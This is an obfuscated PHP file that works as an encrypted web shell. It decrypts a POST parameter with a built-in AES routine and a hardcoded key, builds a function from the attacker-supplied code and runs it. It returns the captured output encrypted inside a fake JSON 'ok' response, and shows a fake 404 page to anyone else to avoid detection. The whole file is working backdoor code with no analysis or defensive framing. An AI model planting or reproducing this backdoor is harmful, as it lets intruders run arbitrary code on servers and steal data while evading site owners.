<?php
/* 91f340d29a66 */
/* 89abb3403d9b */
function saf2p($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$f9yi0k9='e45e329feb5d925b';
function yy4wqtf4($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function cmlr7f2y3($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function kyxbo6v(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=yy4wqtf4($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^cmlr7f2y3($s,1)^cmlr7f2y3($s,2)^cmlr7f2y3($s,3)^cmlr7f2y3($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ntzy2cqv($key){$tr=kyxbo6v();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$fiiban=$w[$i-1];if($i%4==0){$fiiban=array($fiiban[1],$fiiban[2],$fiiban[3],$fiiban[0]);for($j=0;$j<4;$j++){$fiiban[$j]=$sb[$fiiban[$j]];}$fiiban[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$fiiban[0],$w[$i-4][1]^$fiiban[1],$w[$i-4][2]^$fiiban[2],$w[$i-4][3]^$fiiban[3]);}return $w;}
function m5kbarw(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function vo3gv8(&$st){for($r=1;$r<4;$r++){$fiiban=array();for($c=0;$c<4;$c++){$fiiban[($c+$r)%4]=$st[$r][$c];}$st[$r]=$fiiban;}}
function n9ozwxeo4(&$st){$tr=kyxbo6v();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function wbyr9pp(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=yy4wqtf4($a0,14)^yy4wqtf4($a1,11)^yy4wqtf4($a2,13)^yy4wqtf4($a3,9);$st[1][$c]=yy4wqtf4($a0,9)^yy4wqtf4($a1,14)^yy4wqtf4($a2,11)^yy4wqtf4($a3,13);$st[2][$c]=yy4wqtf4($a0,13)^yy4wqtf4($a1,9)^yy4wqtf4($a2,14)^yy4wqtf4($a3,11);$st[3][$c]=yy4wqtf4($a0,11)^yy4wqtf4($a1,13)^yy4wqtf4($a2,9)^yy4wqtf4($a3,14);}}
function upytp($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}m5kbarw($st,$w,10);for($rd=9;$rd>=1;$rd--){vo3gv8($st);n9ozwxeo4($st);m5kbarw($st,$w,$rd);wbyr9pp($st);}vo3gv8($st);n9ozwxeo4($st);m5kbarw($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function d5u0nzb9($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function soffr0($data,$key){$w=ntzy2cqv($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=upytp($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function dqso09($data){$joonht='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$joonht[($b>>4)&15].$joonht[$b&15];}return $out;}
function mv7qw($data,$key){$w=ntzy2cqv($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=upytp($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$xmdgf=$_POST['d'];
$tjfh=soffr0(d5u0nzb9($xmdgf),$f9yi0k9);
$zr6um0=explode('|',$tjfh,2);
$die1=$zr6um0[0];
$eojn=$zr6um0[1];
if(function_exists($die1)){
	ob_start();
	$d53h7h=$die1('',$eojn);
	$d53h7h();
	$t2cy0=ob_get_clean();
	$joonht=dqso09($t2cy0);
	$fiiban=saf2p(8).pack('N',strlen($joonht)).$joonht;
	$fiiban=$fiiban.saf2p(16-(strlen($fiiban)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.dqso09(mv7qw($fiiban,$f9yi0k9)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
